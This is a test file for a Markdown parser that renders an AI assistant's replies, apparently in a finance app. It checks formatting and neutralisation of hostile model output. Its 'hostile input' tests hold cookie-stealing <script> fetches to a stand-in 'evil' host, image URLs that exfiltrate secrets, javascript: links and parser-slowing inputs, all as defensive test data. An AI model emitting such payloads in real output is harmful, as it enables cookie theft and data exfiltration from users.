// The assistant's Markdown subset (plan 49 §4.4). What is pinned here is the
// security half as much as the formatting half: hostile model output must come
// out as a tree of plain strings, images never become anything loadable, and
// the parser stays fast on input built to make it slow.

import {describe, expect, it} from "vitest";
import {markNumbers, MAX_MARKDOWN_CHARS, parseInline, parseMarkdown, plainText, type Block, type Inline} from "./markdown";

const text = (t: string): Inline => ({type: "text", text: t});
const para = (...children: Inline[]): Block => ({type: "paragraph", children});

/** Every string anywhere in the tree, for "does this text survive literally" checks. */
function allText(blocks: readonly Block[]): string {
    return blocks
        .map((block) => {
            switch (block.type) {
                case "paragraph":
                case "heading":
                    return plainText(block.children);
                case "code":
                    return block.text;
                case "blockquote":
                    return allText(block.children);
                case "list":
                    return block.items.map(allText).join("\n");
                case "table":
                    return [...block.header, ...block.rows.flat()].map(plainText).join(" ");
                case "rule":
                    return "";
            }
        })
        .join("\n");
}

/** Every node type in the tree, flattened. */
function nodeTypes(value: unknown): string[] {
    if (Array.isArray(value)) return value.flatMap(nodeTypes);
    if (typeof value !== "object" || value === null) return [];
    const record = value as Record<string, unknown>;
    return [...(typeof record.type === "string" ? [record.type] : []), ...Object.values(record).flatMap(nodeTypes)];
}

describe("UNIT parseMarkdown", () => {
    describe("blocks", () => {
        it("splits paragraphs on blank lines and keeps single newlines as breaks", () => {
            expect(parseMarkdown("one\ntwo\n\nthree")).toEqual([para(text("one"), {type: "break"}, text("two")), para(text("three"))]);
        });

        it("reads ATX headings, dropping closing hashes", () => {
            expect(parseMarkdown("# Title\n### Sub ###")).toEqual([
                {type: "heading", level: 1, children: [text("Title")]},
                {type: "heading", level: 3, children: [text("Sub")]},
            ]);
        });

        it("keeps a #hashtag with no space as text", () => {
            expect(parseMarkdown("#hashtag")).toEqual([para(text("#hashtag"))]);
        });

        it("reads bullet lists, numbered lists with their start, and nesting", () => {
            const [bullets, numbers] = parseMarkdown("- a\n- b\n  - c\n\n3. x\n4. y");
            expect(bullets).toEqual({
                type: "list",
                ordered: false,
                start: 1,
                items: [[para(text("a"))], [para(text("b")), {type: "list", ordered: false, start: 1, items: [[para(text("c"))]]}]],
            });
            expect(numbers).toEqual({type: "list", ordered: true, start: 3, items: [[para(text("x"))], [para(text("y"))]]});
        });

        it("keeps a lazy continuation line in its list item", () => {
            expect(parseMarkdown("- first\nstill first\n- second")).toEqual([
                {type: "list", ordered: false, start: 1, items: [[para(text("first"), {type: "break"}, text("still first"))], [para(text("second"))]]},
            ]);
        });

        it("reads fenced code verbatim, with its language", () => {
            expect(parseMarkdown("```sh\nhledger bal **not bold**\n<b>x</b>\n```\nafter")).toEqual([
                {type: "code", lang: "sh", text: "hledger bal **not bold**\n<b>x</b>"},
                para(text("after")),
            ]);
        });

        it("reads tilde fences and needs a closing fence at least as long", () => {
            expect(parseMarkdown("~~~~\n~~~\nstill code\n~~~~")).toEqual([{type: "code", lang: "", text: "~~~\nstill code"}]);
        });

        it("runs an unclosed fence to the end instead of losing the text", () => {
            expect(parseMarkdown("```\nline 1\nline 2")).toEqual([{type: "code", lang: "", text: "line 1\nline 2"}]);
        });

        it("reads blockquotes, including nested ones and lazy lines", () => {
            expect(parseMarkdown("> quoted\nlazy\n> > deeper")).toEqual([
                {
                    type: "blockquote",
                    children: [para(text("quoted"), {type: "break"}, text("lazy")), {type: "blockquote", children: [para(text("deeper"))]}],
                },
            ]);
        });

        it("reads horizontal rules", () => {
            expect(parseMarkdown("a\n\n---\n\n* * *\nb")).toEqual([para(text("a")), {type: "rule"}, {type: "rule"}, para(text("b"))]);
        });

        it("reads GitHub tables with alignment, escaped pipes and ragged rows", () => {
            const [table] = parseMarkdown("| Payee | Amount |\n|:--|--:|\n| Shop \\| Co | $5 |\n| `a|b` |\n| x | y | extra |");
            expect(table).toEqual({
                type: "table",
                align: ["left", "right"],
                header: [[text("Payee")], [text("Amount")]],
                rows: [
                    [[text("Shop | Co")], [text("$5")]],
                    [[{type: "code", text: "a|b"}], []],
                    [[text("x")], [text("y")]],
                ],
            });
        });

        it("doesn't read a pipe in prose as a table", () => {
            expect(parseMarkdown("a | b\nnot a delimiter")).toEqual([para(text("a | b"), {type: "break"}, text("not a delimiter"))]);
        });

        it("lets a heading, list or fence interrupt a paragraph", () => {
            expect(nodeTypes(parseMarkdown("text\n# H\ntext\n- item\ntext\n```\ncode\n```"))).toEqual(
                expect.arrayContaining(["paragraph", "heading", "list", "code"])
            );
        });

        it("normalises CRLF", () => {
            expect(parseMarkdown("a\r\nb\r\n\r\nc")).toEqual([para(text("a"), {type: "break"}, text("b")), para(text("c"))]);
        });

        it("returns nothing for empty or blank input", () => {
            expect(parseMarkdown("")).toEqual([]);
            expect(parseMarkdown("  \n\n\t")).toEqual([]);
        });
    });

    describe("inlines", () => {
        it("reads bold, italic, and the two nested", () => {
            expect(parseInline("**b** and *i* and __b__ and _i_", 0)).toEqual([
                {type: "strong", children: [text("b")]},
                text(" and "),
                {type: "em", children: [text("i")]},
                text(" and "),
                {type: "strong", children: [text("b")]},
                text(" and "),
                {type: "em", children: [text("i")]},
            ]);
            expect(parseInline("**bold *and italic* too**", 0)).toEqual([
                {type: "strong", children: [text("bold "), {type: "em", children: [text("and italic")]}, text(" too")]},
            ]);
        });

        it("leaves snake_case and spaced asterisks alone", () => {
            expect(parseInline("expenses:food_and_drink costs 2 * 3 * 4", 0)).toEqual([text("expenses:food_and_drink costs 2 * 3 * 4")]);
        });

        it("keeps an unclosed marker as text", () => {
            expect(parseInline("**never closed", 0)).toEqual([text("**never closed")]);
            expect(parseInline("`never closed", 0)).toEqual([text("`never closed")]);
        });

        it("reads inline code literally, with double backticks holding a single one", () => {
            expect(parseInline("run `hledger -f a.journal bal **x**` now", 0)).toEqual([
                text("run "),
                {type: "code", text: "hledger -f a.journal bal **x**"},
                text(" now"),
            ]);
            expect(parseInline("``a ` b``", 0)).toEqual([{type: "code", text: "a ` b"}]);
        });

        it("honours backslash escapes", () => {
            expect(parseInline("\\*not em\\* and \\[not link\\](x)", 0)).toEqual([text("*not em* and [not link](x)")]);
        });

        it("reads links with their URL, balanced parentheses and a title", () => {
            expect(parseInline('see [the docs](https://example.org/a_(b) "Title") now', 0)).toEqual([
                text("see "),
                {type: "link", url: "https://example.org/a_(b)", children: [text("the docs")]},
                text(" now"),
            ]);
        });

        it("reads <https://…> autolinks and leaves other angle brackets as text", () => {
            expect(parseInline("<https://example.org/x> and <b>bold</b>", 0)).toEqual([
                {type: "link", url: "https://example.org/x", children: [text("https://example.org/x")]},
                text(" and <b>bold</b>"),
            ]);
        });

        it("keeps a bracket with no target as text", () => {
            expect(parseInline("[1] and [x] (y)", 0)).toEqual([text("[1] and [x] (y)")]);
        });
    });

    describe("hostile input", () => {
        it("keeps <script> as literal text", () => {
            const source = '<script>fetch("https://evil/?q="+document.cookie)</script>';
            const blocks = parseMarkdown(source);
            expect(blocks).toEqual([para(text(source))]);
        });

        it("keeps <img onerror> and <iframe> as literal text", () => {
            const source = '<img src=x onerror="alert(1)"> <iframe src="https://evil"></iframe>';
            expect(allText(parseMarkdown(source))).toBe(source);
            expect(nodeTypes(parseMarkdown(source))).toEqual(["paragraph", "text"]);
        });

        it("turns an exfiltration image into its alt text and drops the URL", () => {
            const blocks = parseMarkdown("Here: ![x](https://evil/?q=secret)");
            expect(blocks).toEqual([para(text("Here: "), {type: "image", alt: "x"})]);
            expect(JSON.stringify(blocks)).not.toContain("evil");
            expect(plainText((blocks[0] as {children: Inline[]}).children)).toBe("Here: [image: x]");
        });

        it("drops the URL of an image hidden inside a link", () => {
            const blocks = parseMarkdown("[![logo](https://evil/i.png?d=secret)](https://example.org)");
            expect(JSON.stringify(blocks)).not.toContain("evil");
            expect(blocks).toEqual([para({type: "link", url: "https://example.org", children: [{type: "image", alt: "logo"}]})]);
        });

        it("keeps a javascript: link as a URL string to show, never anything else", () => {
            const blocks = parseMarkdown("[click me](javascript:alert(document.cookie))");
            expect(blocks).toEqual([para({type: "link", url: "javascript:alert(document.cookie)", children: [text("click me")]})]);
        });

        it("keeps HTML inside a fence as code text", () => {
            expect(parseMarkdown("```html\n<script>alert(1)</script>")).toEqual([{type: "code", lang: "html", text: "<script>alert(1)</script>"}]);
        });

        it("keeps data: and protocol-relative image URLs out of the tree too", () => {
            const blocks = parseMarkdown("![a](data:image/png;base64,AAAA) ![b](//evil/x)");
            expect(JSON.stringify(blocks)).not.toMatch(/data:|evil/);
        });

        it("caps very long input and still shows the rest as text", () => {
            const source = `${"a".repeat(MAX_MARKDOWN_CHARS)}**tail**`;
            const blocks = parseMarkdown(source);
            expect(blocks).toHaveLength(2);
            expect(blocks[1]).toEqual(para(text("**tail**")));
        });

        it("caps nesting", () => {
            const deep = `${"> ".repeat(500)}bottom`;
            const blocks = parseMarkdown(deep);
            expect(allText(blocks)).toContain("bottom");
            expect(JSON.stringify(blocks).match(/blockquote/g)?.length).toBeLessThanOrEqual(9);
        });

        it.each([
            ["unclosed asterisks", "*a ".repeat(30_000)],
            ["unclosed underscores", "_a ".repeat(30_000)],
            ["unclosed backticks", "`a ".repeat(30_000)],
            ["unclosed brackets", "[a ".repeat(30_000)],
            ["nested brackets", "[".repeat(20_000) + "]".repeat(20_000)],
            ["bracket then paren runs", "[a](".repeat(20_000)],
            ["alternating markers", "*_".repeat(40_000)],
            ["many list items", "- a\n".repeat(20_000)],
            ["many table rows", "|a|b|\n|-|-|\n" + "|x|y|\n".repeat(20_000)],
            ["many quote lines", "> a\n".repeat(20_000)],
        ])("stays fast on %s", (_name, source) => {
            const started = performance.now();
            const blocks = parseMarkdown(source);
            expect(performance.now() - started).toBeLessThan(2_000);
            expect(blocks.length).toBeGreaterThan(0);
        });
    });

    describe("UNIT markNumbers", () => {
        const flagged = (text: string, numbers: string[]) =>
            markNumbers(text, numbers)
                .filter((s) => s.unverified)
                .map((s) => s.text);

        it("flags each occurrence, keeping the text intact", () => {
            const segments = markNumbers("Rent was $999.99, and again $999.99.", ["$999.99"]);
            expect(segments.map((s) => s.text).join("")).toBe("Rent was $999.99, and again $999.99.");
            expect(segments.filter((s) => s.unverified)).toHaveLength(2);
        });

        it("matches whole numbers only", () => {
            expect(flagged("$1999.99 and $999.995 and $999.99", ["$999.99"])).toEqual(["$999.99"]);
            expect(flagged("about 42 or 420 or 4.2 or 1,42", ["42"])).toEqual(["42"]);
            expect(flagged("x 42.", ["42"])).toEqual(["42"]);
        });

        it("prefers the longer of two overlapping numbers", () => {
            expect(flagged("total $1,234.50 today", ["1,234", "$1,234.50"])).toEqual(["$1,234.50"]);
        });

        it("leaves text alone with nothing to flag", () => {
            expect(markNumbers("plain", [])).toEqual([{text: "plain", unverified: false}]);
            expect(markNumbers("plain", [""])).toEqual([{text: "plain", unverified: false}]);
        });
    });
});
